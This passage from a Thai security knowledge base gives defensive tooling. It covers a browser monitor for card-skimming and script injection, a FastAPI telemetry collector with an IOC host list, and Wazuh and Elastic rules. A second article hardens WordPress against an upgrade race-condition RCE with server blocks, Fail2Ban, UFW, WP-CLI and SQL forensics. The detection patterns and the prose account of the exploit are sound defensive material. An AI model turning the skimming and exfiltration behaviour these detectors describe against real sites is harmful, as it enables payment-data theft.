        return { valid: false, reason: `Dangerous protocol (${parsed.protocol})`, host: parsed.protocol };
      }
      if (!allowedSet.has(parsed.hostname)) {
        return { valid: false, reason: 'Unauthorized external host', host: parsed.hostname };
      }
      return { valid: true, host: parsed.hostname };
    } catch {
      return { valid: false, reason: 'Malformed URI', host: rawUrl };
    }
  }

  function initPerformanceMonitor() {
    if (!('PerformanceObserver' in window)) return;
    const perfObserver = new PerformanceObserver((list) => {
      for (const entry of list.getEntries()) {
        if (entry.name.includes(CONFIG.reportEndpoint)) continue;
        if (entry.initiatorType === 'script') {
          const check = evaluateUrl(entry.name, CONFIG.allowedScriptHosts);
          if (!check.valid) sendTelemetry('UNAUTHORIZED_SCRIPT_NETWORK_LOAD', 'HIGH', { uri: entry.name, host: check.host, reason: check.reason });
        } else if (['fetch', 'xmlhttprequest', 'beacon'].includes(entry.initiatorType)) {
          const check = evaluateUrl(entry.name, CONFIG.allowedConnectHosts);
          if (!check.valid) sendTelemetry('SUSPICIOUS_DATA_EXFILTRATION', 'CRITICAL', { initiator: entry.initiatorType, uri: entry.name, host: check.host, reason: check.reason });
        }
      }
    });
    perfObserver.observe({ type: 'resource', buffered: true });
  }

  function inspectElement(node) {
    if (node.nodeType !== Node.ELEMENT_NODE) return;
    const tag = node.tagName.toUpperCase();
    if (tag === 'SCRIPT') {
      if (node.src) {
        const check = evaluateUrl(node.src, CONFIG.allowedScriptHosts);
        if (!check.valid) sendTelemetry('DOM_SCRIPT_INJECTION', 'CRITICAL', { target: 'SCRIPT[src]', uri: node.src, reason: check.reason });
      } else if (node.textContent) {
        const matched = CONFIG.suspiciousPatterns.find((rx) => rx.test(node.textContent));
        if (matched) sendTelemetry('SUSPICIOUS_INLINE_SCRIPT_INJECTION', 'CRITICAL', { target: 'SCRIPT[inline]', matched_rule: matched.toString(), snippet: node.textContent.slice(0, 180) });
      }
    } else if (tag === 'IFRAME') {
      const check = evaluateUrl(node.src, CONFIG.allowedFrameHosts);
      if (!check.valid) sendTelemetry('UNAUTHORIZED_IFRAME_INJECTION', 'HIGH', { target: 'IFRAME', uri: node.src || 'about:blank', reason: check.reason });
    } else if (tag === 'INPUT') {
      const attrDump = `${node.name} ${node.id} ${node.placeholder} ${node.autocomplete}`.toLowerCase();
      if (/(card|cc-|cvv|cvc|expir|pan)/i.test(attrDump) && !node.closest('[data-trusted-payment]')) {
        sendTelemetry('DYNAMIC_PAYMENT_INPUT_INJECTION', 'CRITICAL', { target: 'INPUT', input_signature: attrDump.trim().slice(0, 100) });
      }
    }
  }

  function walkAndInspect(rootNode) {
    inspectElement(rootNode);
    if (rootNode.querySelectorAll) {
      rootNode.querySelectorAll('script, iframe, input, object, embed').forEach(inspectElement);
    }
  }

  function initDomMonitor() {
    const domObserver = new MutationObserver((mutations) => {
      for (const mutation of mutations) {
        if (mutation.type === 'childList') {
          mutation.addedNodes.forEach(walkAndInspect);
        } else if (mutation.type === 'attributes') {
          const target = mutation.target;
          if (target.tagName === 'FORM' && mutation.attributeName === 'action') {
            const check = evaluateUrl(target.getAttribute('action'), CONFIG.allowedConnectHosts);
            if (!check.valid) sendTelemetry('FORM_ACTION_HIJACKED', 'CRITICAL', { target: 'FORM[action]', uri: target.getAttribute('action'), reason: check.reason });
          } else if ((target.tagName === 'SCRIPT' || target.tagName === 'IFRAME') && mutation.attributeName === 'src') {
            inspectElement(target);
          }
        }
      }
    });
    domObserver.observe(document.documentElement, { childList: true, subtree: true, attributes: true, attributeFilter: ['src', 'action', 'onload', 'onerror'] });
  }

  initPerformanceMonitor();
  initDomMonitor();
})();
```

---

## 3. Backend Telemetry Collector API ด้วย FastAPI (กรอง Extension Noise & ทำ Crowd Correlation)

คัดกรอง False Positives จาก Browser Extensions (`chrome-extension://`, `moz-extension://`) และทำ **Crowd Threshold**: หากพบ Signature เดียวกันจากผู้ใช้ **`>= 5` Unique IPs ภายใน 5 นาที** จะยกระดับเป็น **`supply_chain_suspect: true` (`CRITICAL`)** ทันที!

```python
import hashlib, json, os, time
from collections import defaultdict
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse
from fastapi import FastAPI, Header, HTTPException, Request, Response
from pydantic import BaseModel, Field, ValidationError

app = FastAPI(docs_url=None, redoc_url=None)

ALLOWED_ORIGINS = {"https://example.com", "https://www.example.com"}
EXTENSION_SCHEMES = ("chrome-extension://", "moz-extension://", "safari-web-extension://", "ms-browser-extension://")
TRUSTED_HOST_SUFFIXES = (".optimizely.com", ".googletagmanager.com", ".google-analytics.com", ".stripe.com", ".adyen.com")
KNOWN_IOC_PATTERNS = ("1688360.cc", "webshell.lol", ".icu")
LOG_FILE = "/var/log/security/client-telemetry.json"

ip_rate_tracker: Dict[str, List[float]] = defaultdict(list)
crowd_correlation: Dict[str, Dict[str, Any]] = defaultdict(lambda: {"ips": set(), "first_seen": time.time()})

class TelemetryDetails(BaseModel):
    initiator: Optional[str] = None
    uri: Optional[str] = Field(default=None, max_length=2048)
    host: Optional[str] = Field(default=None, max_length=255)
    target: Optional[str] = Field(default=None, max_length=100)
    reason: Optional[str] = Field(default=None, max_length=255)
    matched_rule: Optional[str] = Field(default=None, max_length=255)
    snippet: Optional[str] = Field(default=None, max_length=300)
    input_signature: Optional[str] = Field(default=None, max_length=150)

class ClientTelemetryPayload(BaseModel):
    timestamp: str
    event_type: str = Field(..., max_length=64)
    severity: str = Field(..., pattern="^(LOW|MEDIUM|HIGH|CRITICAL)$")
    page_url: str = Field(..., max_length=2048)
    user_agent: str = Field(..., max_length=512)
    details: TelemetryDetails

@app.post("/api/v1/security/client-telemetry", status_code=204)
async def collect_telemetry(request: Request, origin: Optional[str] = Header(default=None)):
    if origin and origin not in ALLOWED_ORIGINS:
        raise HTTPException(status_code=403, detail="Invalid origin")

    client_ip = request.headers.get("X-Real-IP") or (request.client.host if request.client else "0.0.0.0")
    now = time.time()
    ip_rate_tracker[client_ip] = [t for t in ip_rate_tracker[client_ip] if now - t < 60]
    if len(ip_rate_tracker[client_ip]) >= 30:
        return Response(status_code=429)
    ip_rate_tracker[client_ip].append(now)

    raw_body = await request.body()
    if len(raw_body) > 16384:
        raise HTTPException(status_code=413, detail="Payload too large")

    try:
        payload = ClientTelemetryPayload.model_validate_json(raw_body)
    except ValidationError:
        raise HTTPException(status_code=400, detail="Malformed telemetry schema")

    uri = (payload.details.uri or "").strip().lower()
    host = (payload.details.host or "").strip().lower()
    snippet = (payload.details.snippet or "").lower()

    if uri.startswith(EXTENSION_SCHEMES) or any(s in snippet for s in EXTENSION_SCHEMES):
        return Response(status_code=204)
    if host and any(host.endswith(sfx) for sfx in TRUSTED_HOST_SUFFIXES):
        return Response(status_code=204)

    ioc_hit = any(ioc in uri or ioc in host for ioc in KNOWN_IOC_PATTERNS)
    severity = "CRITICAL" if ioc_hit else ("MEDIUM" if payload.event_type == "DYNAMIC_PAYMENT_INPUT_INJECTION" else payload.severity)

    parsed_page = urlparse(payload.page_url)
    sig_raw = f"{payload.event_type}:{parsed_page.path}:{payload.details.host or payload.details.matched_rule}"
    sig_hash = hashlib.sha256(sig_raw.encode()).hexdigest()[:16]

    entry = crowd_correlation[sig_hash]
    if now - entry["first_seen"] > 300:
        entry["ips"] = {client_ip}
        entry["first_seen"] = now
    else:
        entry["ips"].add(client_ip)

    unique_ips = len(entry["ips"])
    is_supply_chain = unique_ips >= 5
    if is_supply_chain:
        severity = "CRITICAL"

    enriched = {
        "received_at": datetime.now(timezone.utc).isoformat(),
        "client_ip": client_ip,
        "event_type": payload.event_type,
        "severity": severity,
        "supply_chain_suspect": is_supply_chain,
        "unique_affected_ips_5m": unique_ips,
        "signature_id": sig_hash,
        "page_url": payload.page_url,
        "user_agent": payload.user_agent,
        "details": payload.details.model_dump(exclude_none=True),
    }
    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(enriched, ensure_ascii=False) + "\n")
    return Response(status_code=204)
```

---

## 4. กฎตรวจจับบน Wazuh SIEM & Elastic Security (NDJSON Pipeline)

### 4.1 Wazuh Custom JSON Rules (`/var/ossec/etc/rules/local_client_integrity_rules.xml`)
ตั้ง `<localfile><log_format>json</log_format><location>/var/log/security/client-telemetry.json</location></localfile>` บน Agent แล้วเพิ่มกฎบน Manager:

```xml
<group name="web,client_integrity,supply_chain,">
  <rule id="100500" level="3">
    <decoded_as>json</decoded_as>
    <field name="signature_id">^[a-f0-9]{16}$</field>
    <field name="event_type">\w+</field>
    <description>Client Integrity Telemetry: $(event_type) detected on $(page_url)</description>
  </rule>

  <rule id="100501" level="10">
    <if_sid>100500</if_sid>
    <field name="event_type">^UNAUTHORIZED_SCRIPT_NETWORK_LOAD$|^DOM_SCRIPT_INJECTION$|^UNAUTHORIZED_IFRAME_INJECTION$</field>
    <description>Client-Side Injection: $(event_type) from $(details.host) on $(page_url)</description>
    <mitre><id>T1189</id><id>T1059.007</id></mitre>
  </rule>

  <rule id="100502" level="12">
    <if_sid>100500</if_sid>
    <field name="event_type">^SUSPICIOUS_DATA_EXFILTRATION$|^FORM_ACTION_HIJACKED$|^SUSPICIOUS_INLINE_SCRIPT_INJECTION$</field>
    <description>CRITICAL Client-Side Skimmer/Exfiltration: $(event_type) targeting $(details.uri) on $(page_url)</description>
    <mitre><id>T1056</id><id>T1041</id></mitre>
  </rule>

  <rule id="100503" level="14">
    <if_sid>100500</if_sid>
    <field name="supply_chain_suspect">^true$</field>
    <description>CONFIRMED Supply-Chain Compromise: Multiple clients ($(unique_affected_ips_5m) IPs) affected on $(page_url)</description>
    <mitre><id>T1195.002</id></mitre>
  </rule>
</group>
```

### 4.2 Elastic SIEM Threshold Rule (ตรวจจับการระบาดระดับ Supply Chain จาก `cardinality` ของ `source.ip >= 5`)
ให้ Filebeat อ่านไฟล์ NDJSON ส่งเข้า Ingest Pipeline แปลงฟิลด์เป็น ECS (`source.ip`, `url.original`, `destination.domain`) แล้วผูกกฎ Threshold ใน Kibana Security API:
```json
{
  "name": "Confirmed Web Supply-Chain Outbreak (Multi-Client Anomaly)",
  "risk_score": 95,
  "severity": "critical",
  "type": "threshold",
  "language": "kuery",
  "index": ["logs-client.integrity-*"],
  "query": "event.dataset: \"client.integrity\" and not client_telemetry.severity: \"LOW\"",
  "threshold": {
    "field": ["client_telemetry.signature_id"],
    "value": 1,
    "cardinality": [{ "field": "source.ip", "value": 5 }]
  },
  "interval": "1m",
  "from": "now-5m",
  "tags": ["Supply Chain Outbreak", "T1195.002"]
}
```

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/01 - OWASP Top 10 & Web Exploits/แนวทางรับมือช่องโหว่ WordPress Core Race Condition RCE (4.7-7.1.3) - Web Log Hunting, Fail2Ban-Line Notify-UFW, WP-CLI & Direct SQL Forensics.md | Tags: apache, fail2ban, line-notify, mysql-forensics, nginx, race-condition, rce, toctou, ufw, wordpress, wp-cli | โยงถึง: -]

# 🛡️ แนวทางรับมือช่องโหว่ WordPress Core Race Condition RCE (`4.7`–`7.1.3`): Web Log Hunting, `Fail2Ban` + `Line Notify` + `UFW`, `WP-CLI` & Direct SQL Forensics

> **แหล่งอ้างอิงข่าวกรอง:** รายงานจาก *Wordfence Threat Intelligence*, *WordPress Security Release 7.1.4* และ *Cybersecurity News (พ.ย. 2569)* เปิดเผยแคมเปญโจมตีแบบหว่านแห (`Mass Campaign`) ต่อช่องโหว่ **Race Condition (`TOCTOU`) ในกระบวนการอัปเกรด WordPress Core** โดย Wordfence ตรวจพบและสกัดกั้นความพยายามโจมตีสูงถึง **60,471 ครั้งภายใน 24 ชั่วโมงเดียว**

---

## 1. วิเคราะห์กลไกช่องโหว่ WordPress Core Upgrade Race Condition RCE

- **เวอร์ชันที่ได้รับผลกระทบ:** WordPress Core **`4.7` ถึง `7.1.3`**
- **เวอร์ชันแพตช์แก้ไข (ออกเมื่อ 28 ตุลาคม 2569):** **`7.1.4`**, `7.0.8`, `6.9.11` (พร้อม Backport ย้อนหลังไปจนถึง `4.7.39`) โดยการแก้ไขประกอบด้วย:
  1. เพิ่มอักขระสุ่ม **16 ตัวอักษร (`16 Random Characters`)** ลงในชื่อโฟลเดอร์ชั่วคราวระหว่างอัปเกรด
  2. ปิดกั้นการเข้าถึงตัวติดตั้ง (`Block Installer Access`)
  3. ป้องกันไฟล์ `wp-config.php` จากการถูกคัดลอก
- **กลไกการเจาะระบบ (`Unauthenticated TOCTOU RCE`):**
  1. ขณะระบบกำลังอัปเกรด WordPress จะแตกไฟล์ติดตั้งลงใน Temporary Directory ภายใต้ `wp-content/upgrade/` ซึ่งในเวอร์ชันเก่ามีชื่อโฟลเดอร์ที่คาดเดาได้ง่ายและสามารถเข้าถึงผ่าน HTTP จากสาธารณะได้ชั่วขณะ
  2. ผู้โจมตีใช้ Automated Scanner ยิง HTTP Request ซ้ำด้วยความถี่ระดับมิลลิวินาทีเพื่อแย่งชิงหน้าต่างเวลาสั้นๆ (`Exploit Window`) โดยไม่ต้องยืนยันตัวตน (`Unauthenticated`)
  3. เมื่อจับจังหวะสำเร็จ ผู้โจมตีสามารถสั่งให้ตัวติดตั้งชั่วคราวของ WordPress เชื่อมต่อไปยัง **ฐานข้อมูลภายนอกที่ผู้โจมตีควบคุมเอง** ส่งผลให้เกิด **`Remote Code Execution (RCE)`** ยึดเครื่องเซิร์ฟเวอร์และอาจลุกลามข้ามเว็บไซต์ในสภาพแวดล้อมแบบ `Shared Hosting` ได้
- **ช่องว่างความเสี่ยงของผู้ใช้ปลั๊กอินฟรี:** ผู้ใช้งาน `Wordfence Free` ต้องรอกฎ Firewall Rule นานถึง **30 วันหลังผู้ใช้ Premium** (ได้รับกฎวันที่ 27 พฤศจิกายน 2569) จึงจำเป็นต้องบล็อกที่ระดับ Web Server / Edge WAF ทันที และห้ามสันนิษฐานว่าระบบ Auto-update ทำงานสำเร็จเองโดยไม่ตรวจสอบยืนยัน

---

## 2. การทำ Edge Hardening บน `Nginx` & `Apache` และการล่าภัยใน Web Access Logs

### 2.1 บล็อกการเข้าถึง `/wp-content/upgrade/` จากภายนอกระดับ Web Server

#### ก. สำหรับ Nginx (`Server Block` — วางไว้ก่อนบล็อก `location ~ \.php$`)
```nginx
# Block public access to the WordPress upgrade directory
location ^~ /wp-content/upgrade/ {
    deny all;

    # ปิดการเก็บ Log สำหรับ Path นี้เพื่อป้องกันดิสก์เต็มจาก Bot สแกนรัวๆ (Optional)
    access_log off;
    log_not_found off;
}
```
ทดสอบและรีโหลด:
```bash
sudo nginx -t
sudo systemctl reload nginx
curl -I https://yourdomain.com/wp-content/upgrade/test.txt  # ต้องได้ HTTP/1.1 403 Forbidden
```

#### ข. สำหรับ Apache (`.htaccess` และ `VirtualHost`)
```apache
# วิธีที่ 1: ผ่านไฟล์ .htaccess ที่ Document Root (สำหรับ Shared Hosting ที่ไม่มีสิทธิ์ Root)
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteRule ^wp-content/upgrade/ - [F,L]
</IfModule>

# วิธีที่ 2: ผ่านไฟล์ VirtualHost Config เช่น /etc/apache2/sites-available/yourdomain.conf (ประสิทธิภาพสูงสุด)
<Directory "/var/www/html/wp-content/upgrade">
    Require all denied
</Directory>
```
ทดสอบและรีโหลด Apache:
```bash
sudo apache2ctl configtest
sudo systemctl reload apache2
curl -I https://yourdomain.com/wp-content/upgrade/test.txt  # ต้องได้ 403 Forbidden
```

> **สถาปัตยกรรมระยะยาว (`Immutable Infrastructure`):** สำหรับองค์กรที่ต้องการปิดความเสี่ยง TOCTOU 100% แนะนำให้ยกเลิกการอัปเดตผ่านหน้าเว็บ แล้วใช้ `CI/CD Pipeline` สร้าง Container Image ที่อัปเดต WordPress Core เรียบร้อยแล้วไป Deploy โดยตั้งค่า Web Root บน Production ให้เป็น **`Read-Only`**

### 2.2 คำสั่งตรวจสอบร่องรอยการถูกสแกนโจมตีใน Web Server Access Logs

```bash
# 1. สำหรับ Apache (/var/log/apache2/access.log บน Debian/Ubuntu หรือ /var/log/httpd/access_log บน RHEL/CentOS)
grep "wp-content/upgrade" /var/log/apache2/access.log

# นับจำนวนครั้งที่แต่ละ IP ยิงเข้ามา (เรียงจากมากไปน้อย)
grep "wp-content/upgrade" /var/log/apache2/access.log | awk '{print $1}' | sort | uniq -c | sort -nr

# 2. สำหรับ Nginx (/var/log/nginx/access.log)
grep "wp-content/upgrade" /var/log/nginx/access.log
grep "wp-content/upgrade" /var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c | sort -nr

# 3. ค้นหาย้อนหลังในไฟล์ Archived Logs ที่ถูกบีบอัดด้วย Log Rotation (.gz)
zgrep "wp-content/upgrade" /var/log/nginx/access.log.*.gz
zgrep "wp-content/upgrade" /var/log/apache2/access.log.*.gz
```
- **จุดสังเกต (`Indicators`):** หากพบ IP เดียวกันยิงเข้ามาหลักร้อยถึงหลักพันครั้งในเวลาไล่เลี่ยกัน นั่นคือ `Automated Race Condition Scanner` ให้ตรวจดู **HTTP Status Code** ท้ายบรรทัด: หากเป็น `403` หรือ `404` แปลว่าปลอดภัย แต่หากพบ **`200 OK`** ต้องเข้าสู่กระบวนการตรวจพิสูจน์หลักฐานในฐานข้อมูลและไฟล์ระบบทันที (ดูหัวข้อ 4 และ 5)

---

## 3. ระบบแบน IP อัตโนมัติด้วย `Fail2Ban` + `Recidive Jail` + แจ้งเตือน `Line Notify` + ส่งต่อ `UFW`

### 3.1 สร้าง Filter และ Jail ดักจับผู้สแกน `/wp-content/upgrade/`
1. **สร้างไฟล์ Filter `/etc/fail2ban/filter.d/wp-upgrade-scan.conf`:**
   ```ini
   [Definition]
   # ตรวจจับทุก HTTP Method ที่พุ่งเป้าไปที่ /wp-content/upgrade/
   failregex = ^<HOST> -.*"(GET|POST|HEAD) /wp-content/upgrade/.*" \d+ .*$
   ignoreregex =
   ```
   *ทดสอบ Regex กับ Log จริง:*
   ```bash
   fail2ban-regex /var/log/nginx/access.log /etc/fail2ban/filter.d/wp-upgrade-scan.conf
   ```

2. **ตั้งค่า Whitelist (`ignoreip`), Jail เฉพาะกิจ และ `Recidive Jail` ("คุกซ้อนคุก") ใน `/etc/fail2ban/jail.local`:**
   ```ini
   [DEFAULT]
   # ป้องกันการเผลอบล็อก Localhost และ IP/Subnet ของผู้ดูแลระบบ (คั่นด้วยช่องว่าง ห้ามใช้คอมมา)
   ignoreip = 127.0.0.1/8 ::1 192.168.1.100 203.0.113.0/24

   [wp-upgrade-scan]
   enabled = true
   port = http,https
   filter = wp-upgrade-scan
   # เลือก logpath ให้ตรงกับ Web Server ที่ใช้งาน (Nginx หรือ Apache)
   logpath = /var/log/nginx/access.log
   # logpath = /var/log/apache2/access.log
   # ยิงเกิน 2 ครั้งภายใน 10 นาที (600 วินาที) สั่งแบนพอร์ต 80/443 นาน 24 ชั่วโมง (86400 วินาที)
   maxretry = 2
   findtime = 600
   bantime = 86400

   [recidive]
   # คุกซ้อนคุก: อ่าน Log ของ Fail2Ban เอง หาก IP เดิมถูกแบนซ้ำจาก Jail ใดๆ ครบ 5 ครั้งใน 1 วัน สั่งแบนทุกพอร์ตนาน 1 สัปดาห์
   enabled = true
   logpath = /var/log/fail2ban.log
   banaction = %(banaction_allports)s
   bantime = 1w
   findtime = 1d
   maxretry = 5
   ```

3. **รีสตาร์ทและตรวจสอบการทำงาน:**
   ```bash
   systemctl restart fail2ban
   fail2ban-client get DEFAULT ignoreip
   fail2ban-client status wp-upgrade-scan
   fail2ban-client status recidive
   ```

### 3.2 การเชื่อม Fail2Ban แจ้งเตือนเข้า `Line Notify` (รองรับทั้งตอน `BAN` และ `UNBAN`)
1. **การออก Line Notify Token:** เข้าเว็บไซต์ `https://notify-bot.line.me/th/` -> ล็อกอินบัญชี Line -> เมนู **"หน้าของฉัน" (`My Page`)** -> คลิก **"ออก Token (`Generate Token`)"** -> ตั้งชื่อบอท (เช่น `Fail2Ban`) และเลือกห้องแชต (`1-on-1` หรือกลุ่มทีม) -> คัดลอก Token เก็บไว้ทันที
2. **สร้างสคริปต์ `/usr/local/bin/fail2ban-line.sh`:**
   ```bash
   #!/bin/bash
   TOKEN="YOUR_LINE_NOTIFY_TOKEN"
   IP=$1
   JAIL=$2
   STATUS=$3

   if [ "$STATUS" == "BAN" ]; then
       MESSAGE="🚨 แบน IP: $IP
   จากเงื่อนไข: $JAIL"
   elif [ "$STATUS" == "UNBAN" ]; then
       MESSAGE="✅ ปลดแบน IP: $IP
   จากเงื่อนไข: $JAIL"
   else
       MESSAGE="⚠️ Fail2Ban บล็อก IP: $IP
   จากเงื่อนไข: $JAIL"
   fi

   curl -X POST -H "Authorization: Bearer $TOKEN" -F "message=$MESSAGE" https://notify-api.line.me/api/notify
   ```
   กำหนดสิทธิ์รันและทดสอบส่งจริง:
   ```bash
   chmod +x /usr/local/bin/fail2ban-line.sh
   /usr/local/bin/fail2ban-line.sh 1.1.1.1 Test-Manual BAN
   /usr/local/bin/fail2ban-line.sh 1.1.1.1 Test-Manual UNBAN
   ```
3. **สร้างไฟล์ Action `/etc/fail2ban/action.d/line-notify.conf`:**
   ```ini
   [Definition]
   actionstart =
   actionstop =
   actioncheck =
   actionban = /usr/local/bin/fail2ban-line.sh <ip> <name> BAN
   actionunban = /usr/local/bin/fail2ban-line.sh <ip> <name> UNBAN
   ```
4. **ผูก Action เข้ากับ Jail ใน `/etc/fail2ban/jail.local` แล้วโหลดค่าใหม่:**
   ```ini
   [wp-upgrade-scan]
   enabled = true
   port = http,https
   filter = wp-upgrade-scan
   logpath = /var/log/nginx/access.log
   maxretry = 2
   findtime = 600
   bantime = 86400
   action = %(action_)s
            line-notify
   ```
   ```bash
   fail2ban-client reload
   ```
   *(แนวทางแก้ปัญหาหากข้อความไม่เข้า Line: 1) เช็กสิทธิ์ `chmod +x /usr/local/bin/fail2ban-line.sh` 2) ทดสอบรันสคริปต์ตรงๆ เพื่อดูว่า Token ผิดหรือยังไม่ได้ติดตั้งแพ็กเกจ `curl` (`apt install curl` / `yum install curl`) 3) ตรวจ Error ใน `tail -f /var/log/fail2ban.log` และยืนยันว่าไฟล์คอนฟิกอยู่ใน `action.d` ไม่ใช่ `filter.d`)*

### 3.3 รวมคำสั่งบริหารจัดการ ปลดแบน สรุปสถิติทุก Jail และ Export IP เข้า `UFW`

```bash
# 1. ปลดแบน IP เฉพาะเจาะจง หรือปลดแบนทั้งหมดทุก Jail กรณีฉุกเฉิน
fail2ban-client set wp-upgrade-scan unbanip 192.168.1.50
fail2ban-client unban --all

# 2. One-liner แสดงสถานะและรายชื่อ IP ที่ถูกบล็อกของ "ทุก Jail" พร้อมกันในหน้าเดียว
fail2ban-client status | grep "Jail list:" | sed 's/.*Jail list:\s*//' | tr -d ',' | xargs -n1 fail2ban-client status

# 3. One-liner ดึงเฉพาะ "ตัวเลข IP ล้วนๆ" (ตัดซ้ำ) จากทุก Jail ที่กำลังโดนแบนอยู่
fail2ban-client status | grep "Jail list:" | sed 's/.*Jail list:\s*//' | tr -d ',' | xargs -n1 fail2ban-client status | grep "Banned IP list:" | sed 's/.*Banned IP list:\s*//' | tr ' ' '\n' | grep -v '^$' | sort -u

# 4. ดูสถิติ Top 20 ตัวการ IP ที่โดนแบนบ่อยที่สุดย้อนหลังจากไฟล์ Log
grep -h "Ban " /var/log/fail2ban.log* | awk '{print $NF}' | sort | uniq -c | sort -nr | head -n 20

# 5. Export รายชื่อ IP ที่ถูกแบนทั้งหมดออกเป็นไฟล์ /root/banned_ips.txt เพื่อนำไปใส่ Firewall อื่น (Cloudflare / UFW / iptables)
fail2ban-client status | grep "Jail list:" | sed 's/.*Jail list:\s*//' | tr -d ',' | xargs -n1 fail2ban-client status | grep "Banned IP list:" | sed 's/.*Banned IP list:\s*//' | tr ' ' '\n' | grep -v '^$' | sort -u > /root/banned_ips.txt
cat /root/banned_ips.txt
wc -l /root/banned_ips.txt

# 6. นำไฟล์ /root/banned_ips.txt ไปสั่งบล็อกใน UFW รวดเดียวจบ (One-liner)
while read -r ip; do ufw deny from "$ip" comment 'Fail2Ban-Export'; done < /root/banned_ips.txt && ufw reload
ufw status numbered
```

#### สคริปต์ `/root/ufw-block.sh` สำหรับนำเข้า IP เข้าสู่ UFW แบบใช้งานระยะยาว
```bash
#!/bin/bash

IP_FILE="/root/banned_ips.txt"

# ตรวจสอบว่ามีไฟล์อยู่จริงหรือไม่
if [ ! -f "$IP_FILE" ]; then
    echo "❌ ไม่พบไฟล์ $IP_FILE"
    exit 1
fi

echo "⏳ กำลังเพิ่ม Rule บล็อก IP ลงใน UFW..."

# วนลูปอ่านไฟล์ทีละบรรทัดและข้ามบรรทัดว่าง
while read -r IP; do
    if [ -n "$IP" ]; then
        ufw deny from "$IP" comment 'Fail2Ban-Block'
        echo "Blocked: $IP"
    fi
done < "$IP_FILE"

# รีโหลด UFW เพื่ออัปเดตกฎ
ufw reload
echo "✅ นำเข้า IP และบล็อกใน UFW สำเร็จ!"
```
*(กำหนดสิทธิ์ด้วย `chmod +x /root/ufw-block.sh` แล้วสั่งรัน `/root/ufw-block.sh`)*

---

## 4. การอัปเดตอย่างปลอดภัย ลดพื้นผิวโจมตี และตรวจสอบสิทธิ์ด้วย `WP-CLI`

การใช้ **`WP-CLI`** อัปเดตระบบผ่าน SSH (หรือสั่งงานแบบ Fleet ผ่าน `Ansible`) จะไม่สร้างไฟล์ติดตั้งชั่วคราวในโฟลเดอร์ Public แบบเดียวกับการกดอัปเดตผ่านหน้าเว็บ จึงปิดช่องโหว่ Race Condition ได้อย่างหมดจด

### 4.1 ขั้นตอนอัปเดต WordPress Core, Plugins และ Themes อย่างปลอดภัย
```bash
# 1. สำรองฐานข้อมูลก่อนอัปเดตเสมอ (รันในโฟลเดอร์ Root ของเว็บที่มี wp-config.php)
wp db export backup-before-update.sql
ls -lh backup-before-update.sql

# 2. ตรวจสอบและอัปเดต WordPress Core + โครงสร้างตารางฐานข้อมูล
wp core version
wp core check-update
wp core update
wp core update-db

# 3. ตรวจสอบและอัปเดต Plugins & Themes ทั้งหมด พร้อมล้างแคช
wp plugin list --update=available
wp theme list --update=available
wp plugin update --all && wp theme update --all && wp cache flush
```

### 4.2 การลดพื้นผิวการโจมตี (`Attack Surface Reduction`) ด้วยการกวาดลบ Plugin/Theme ที่ปิดใช้งาน
ปลั๊กอินหรือธีมที่ถูกกด `Deactivate` (`Inactive`) แม้จะไม่แสดงผลหน้าเว็บ แต่ไฟล์ `.php` ยังคงวางอยู่บนเซิร์ฟเวอร์และสามารถถูกยิง HTTP Request เข้ามาเจาะ RCE ได้โดยตรง จึงต้องลบออกจากดิสก์:

```bash
# 1. ตรวจสอบและลบ Inactive Plugins ทั้งหมดรวดเดียว
wp plugin list --status=inactive
wp plugin delete $(wp plugin list --status=inactive --field=name)

# 2. ตรวจสอบและลบ Inactive Themes ที่ไม่ได้ใช้งาน (แนะนำให้เหลือเฉพาะ Active Theme และ Default Theme สำรอง 1 ตัว)
wp theme list --status=inactive
wp theme delete $(wp theme list --status=inactive --field=name)
```

### 4.3 การตรวจสอบและกำจัดบัญชี `Administrator` แปลกปลอมผ่าน WP-CLI
```bash
# 1. เรียกดูบัญชีระดับ Administrator ทั้งหมดพร้อมวันเวลาที่ถูกสร้าง
wp user list --role=administrator --fields=ID,user_login,user_email,user_registered

# 2. กรณีเป็นบัญชีทีมงานจริงแต่สงสัยว่ารหัสผ่านรั่วไหล: บังคับเปลี่ยนรหัสผ่านทันที
wp user update <ID> --user_pass="รหัสผ่านใหม่ที่ซับซ้อนและเดายาก"

# 3. กรณีพบบัญชีต้องสงสัยแต่ยังไม่แน่ใจ: ลดสิทธิ์ (Demote) ลงเป็นแค่ Subscriber ก่อนเพื่อตัดสิทธิ์แก้ไขระบบ
wp user set-role <ID> subscriber

# 4. กรณีมั่นใจว่าเป็นบัญชีเถื่อนของแฮกเกอร์: ลบทิ้งถาวรพร้อมโอนย้ายเนื้อหาไปให้แอดมินตัวจริง
wp user delete <ID> --reassign=<YOUR_ADMIN_ID>
```

---

## 5. การตรวจพิสูจน์หลักฐานเชิงลึกในฐานข้อมูล (`Direct SQL Forensics`) & ตรวจ `Core Checksums`

แฮกเกอร์ระดับสูงมักฝังโค้ดใน `MU-Plugins` หรือ `functions.php` เพื่อเข้าไปแทรกแซง Hook ของ WordPress ทำให้บัญชี Admin ผีไม่ปรากฏทั้งบนหน้า Dashboard และในคำสั่ง `wp user list` ของ WP-CLI การเปิด **`Database Shell` (`wp db cli`)** เพื่อคิวรี MySQL/MariaDB โดยตรงจะทะลุผ่านโค้ดพรางตัวของ PHP ทั้งหมด

### 5.1 ล่าและลบบัญชี Admin ที่ซ่อนตัวในตาราง `wp_users` และ `wp_usermeta`
เปิด Shell ฐานข้อมูลด้วยคำสั่ง `wp db cli` แล้วรัน SQL ต่อไปนี้ *(ปรับ Prefix `wp_` ให้ตรงกับตารางจริงของเว็บไซต์)*:

```sql
-- 1. ดึงรายชื่อบัญชีทั้งหมดที่มีสิทธิ์ administrator จริงในฐานข้อมูล
SELECT u.ID, u.user_login, u.user_email, m.meta_value
FROM wp_users u
INNER JOIN wp_usermeta m ON u.ID = m.user_id
WHERE m.meta_key = 'wp_capabilities'
  AND m.meta_value LIKE '%administrator%';

-- 2. หากพบบัญชีแอดมินเถื่อน (สมมติ ID = 999) ให้ลบออกจากทั้ง 2 ตารางโดยตรง
DELETE FROM wp_users WHERE ID = 999;
DELETE FROM wp_usermeta WHERE user_id = 999;
```

### 5.2 สแกนและผ่าตัดคลีน Backdoor ที่ฝังในตาราง `wp_options` (`Autoload Persistence`)
